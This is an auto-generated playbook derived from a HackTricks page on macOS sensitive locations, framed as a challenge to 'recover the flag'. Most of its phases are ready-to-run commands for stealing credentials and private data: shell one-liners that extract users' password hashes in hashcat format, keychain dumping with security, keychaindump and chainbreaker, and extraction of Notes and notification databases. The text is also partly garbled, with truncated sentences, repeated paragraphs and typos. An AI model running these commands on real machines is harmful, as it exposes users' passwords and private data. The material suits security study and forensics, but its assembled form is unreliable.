# macOS Sensitive Locations & Interesting Daemons

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7FC198745CAE65E7`
> Repository: shishirsub10/hacktricks
> Original path: macos-hardening/macos-security-and-privilege-escalation/macos-files-folders-and-binaries/macos-sensitive-locations.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-files-folders-and-binaries/macos-sensitive-locations.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

A tool named keychaindump has been developed to extract passwords from macOS keychains, but it faces limitations on newer macOS versions like Big Sur, as indicated in a discussion. The use of keychaindump requires the attacker to gain access and escalate privileges to root. The tool exploits the fact that the keychain is unlocked by default upon user login for convenience, allowing applications to access it without requiring the user's password repeatedly. However, if a user opts to lock their keychain after each use, keychaindump becomes ineffective. Keychaindump operates by targeting a specific process called securityd, described by Apple as a daemon for authorization and cryptographic operations, crucial for accessing the keychain. The extraction process involves identifying a Master Key derived from the user's login password. This key is essential for reading the keychain file. To lo

## Concept

A tool named keychaindump has been developed to extract passwords from macOS keychains, but it faces limitations on newer macOS versions like Big Sur, as indicated in a discussion. The use of keychaindump requires the attacker to gain access and escalate privileges to root. The tool exploits the fact that the keychain is unlocked by default upon user login for convenience, allowing applications to access it without requiring the user's password repeatedly. However, if a user opts to lock their keychain after each use, keychaindump becomes ineffective. Keychaindump operates by targeting a specific process called securityd, described by Apple as a daemon for authorization and cryptographic operations, crucial for accessing the keychain. The extraction process involves identifying a Master Key derived from the user's login password. This key is essential for reading the keychain file. To lo

## Objective

Reproduce the documented solution for macOS Sensitive Locations & Interesting Daemons and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Shadow Passwords
- Shadow Passwords (command 2)
- Keychain Dump
- Keychaindump Overview

## Tools

python, strings, file, volatility, hashcat, john, git

## Phases

### analysis: Shadow Passwords

Shadow password is stored with the user's configuration in plists located in /var/db/dslocal/nodes/Default/users/.\ The following oneliner can be use to dump all the information about the users (including hash info): {% code overflow="wrap" %} Scripts like this one or this one can be used to transform the hash to hashcat format. An alternative one-liner which will dump creds of all non-service accounts in hashcat format -m 7100 (macOS PBKDF2-SHA512): {% code overflow="wrap" %}

```bash
for l in /var/db/dslocal/nodes/Default/users/*; do if [ -r "$l" ];then echo "$l"; defaults read "$l"; fi; done
```

### analysis: Shadow Passwords (command 2)

Shadow password is stored with the user's configuration in plists located in /var/db/dslocal/nodes/Default/users/.\ The following oneliner can be use to dump all the information about the users (including hash info): {% code overflow="wrap" %} Scripts like this one or this one can be used to transform the hash to hashcat format. An alternative one-liner which will dump creds of all non-service accounts in hashcat format -m 7100 (macOS PBKDF2-SHA512): {% code overflow="wrap" %}

```bash
sudo bash -c 'for i in $(find /var/db/dslocal/nodes/Default/users -type f -regex "[^_]*"); do plutil -extract name.0 raw $i | awk "{printf \$0\":\$ml\$\"}"; for j in {iterations,salt,entropy}; do l=$(k=$(plutil -extract ShadowHashData.0 raw $i) && base64 -d <<< $k | plutil -extract SALTED-SHA512-PBKDF2.$j raw -); if [[ $j == iterations ]]; then echo -n $l; else base64 -d <<< $l | xxd -p -c 0 | awk "{printf \"$\"\$0}"; fi; done; echo ""; done'
```

### exfiltration: Keychain Dump

Note that when using the security binary to dump the passwords decrypted, several prompts will ask the user to allow this operation.

```bash
#security
secuirty dump-trust-settings [-s] [-d] #List certificates
security list-keychains #List keychain dbs
security list-smartcards #List smartcards
security dump-keychain | grep -A 5 "keychain" | grep -v "version" #List keychains entries
security dump-keychain -d #Dump all the info, included secrets (the user will be asked for his password, even if root)
```

### exfiltration: Keychaindump Overview

A tool named keychaindump has been developed to extract passwords from macOS keychains, but it faces limitations on newer macOS versions like Big Sur, as indicated in a discussion. The use of keychaindump requires the attacker to gain access and escalate privileges to root. The tool exploits the fact that the keychain is unlocked by default upon user login for convenience, allowing applications to access it without requiring the user's password repeatedly. However, if a user opts to lock their k

```bash
sudo vmmap  | grep MALLOC_TINY
```

### exfiltration: Keychaindump Overview (command 2)

A tool named keychaindump has been developed to extract passwords from macOS keychains, but it faces limitations on newer macOS versions like Big Sur, as indicated in a discussion. The use of keychaindump requires the attacker to gain access and escalate privileges to root. The tool exploits the fact that the keychain is unlocked by default upon user login for convenience, allowing applications to access it without requiring the user's password repeatedly. However, if a user opts to lock their k

```bash
sudo ./keychaindump
```

### exfiltration: **Dump keychain keys (with passwords) with memory dump**

Follow these steps to perform a memory dump

```bash
#Use volafox (https://github.com/n0fate/volafox) to extract possible keychain passwords
# Unformtunately volafox isn't working with the latest versions of MacOS
python vol.py -i ~/Desktop/show/macosxml.mem -o keychaindump

#Try to extract the passwords using the extracted keychain passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

### exfiltration: **Dump keychain keys (with passwords) using users password**

If you know the users password you can use it to dump and decrypt keychains that belong to the user.

```bash
#Prompt to ask for the password
python2.7 chainbreaker.py --dump-all --password-prompt /Users//Library/Keychains/login.keychain-db
```

### analysis: Notifications

You can find the Notifications data in $(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/ Most of the interesting information is going to be in blob. So you will need to extract that content and transform it to human readable or use strings. To access it you can do: {% code overflow="wrap" %}

```bash
cd $(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/
strings $(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/db2/db | grep -i -A4 slack
```

### analysis: Notes

The users notes can be found in ~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite {% code overflow="wrap" %}

```bash
sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite .tables

#To dump it in a readable format:
for i in $(sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select Z_PK from ZICNOTEDATA;"); do sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select writefile('body1.gz.z', ZDATA) from ZICNOTEDATA where Z_PK = '$i';"; zcat body1.gz.Z ; done
```

### analysis: Darwin Notifications

The main daemon for notifications is /usr/sbin/notifyd. In order to receive notifications, clients must register through the com.apple.system.notification_center Mach port (check them with sudo lsmp -p ). The daemon is configurable with the file /etc/notify.conf. The names used for notifications are unique reverse DNS notations and when a notification is sent to one of them, the client(s) that have indicated that can handle it will receive it. It's possible to dump the current status (and see al

**Expected:** ps -ef | grep -i notifyd
    0   376     1   0 15Mar24 ??        27:40.97 /usr/sbin/notifyd

sudo kill -USR2 376

cat /var/run/notifyd_376.status 
[...]
pid: 94379   memory 5   plain 0   port 0   file 0   signal 0   event 0   common 10
  memory: com.apple.system.timezone
  common: com.apple.analyticsd.running
  common: com.apple.CFPreferences._domainsChangedExternally
  common: com.apple.security.octagon.joined-with-bottle
[...]

### analysis: Apple Push Notifications (APN)

In this case, applications can register for topics. The client will generate a token contacting Apple's servers through apsd.\ Then, providers, will have also generated a token and will be able to connect with Apple's servers to send messages to the clients. These messages will be locally received by apsd which will relay the notification to the application waiting for it. The preferences are located in /Library/Preferences/com.apple.apsd.plist. There is a local database of messages located in m

```bash
sudo sqlite3 /Library/Application\ Support/ApplePushService/aps.db
```

### analysis: Apple Push Notifications (APN) (command 2)

In this case, applications can register for topics. The client will generate a token contacting Apple's servers through apsd.\ Then, providers, will have also generated a token and will be able to connect with Apple's servers to send messages to the clients. These messages will be locally received by apsd which will relay the notification to the application waiting for it. The preferences are located in /Library/Preferences/com.apple.apsd.plist. There is a local database of messages located in m

```bash
/System/Library/PrivateFrameworks/ApplePushService.framework/apsctl status
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `macos-hardening/macos-security-and-privilege-escalation/macos-files-folders-and-binaries/macos-sensitive-locations.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-files-folders-and-binaries/macos-sensitive-locations.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
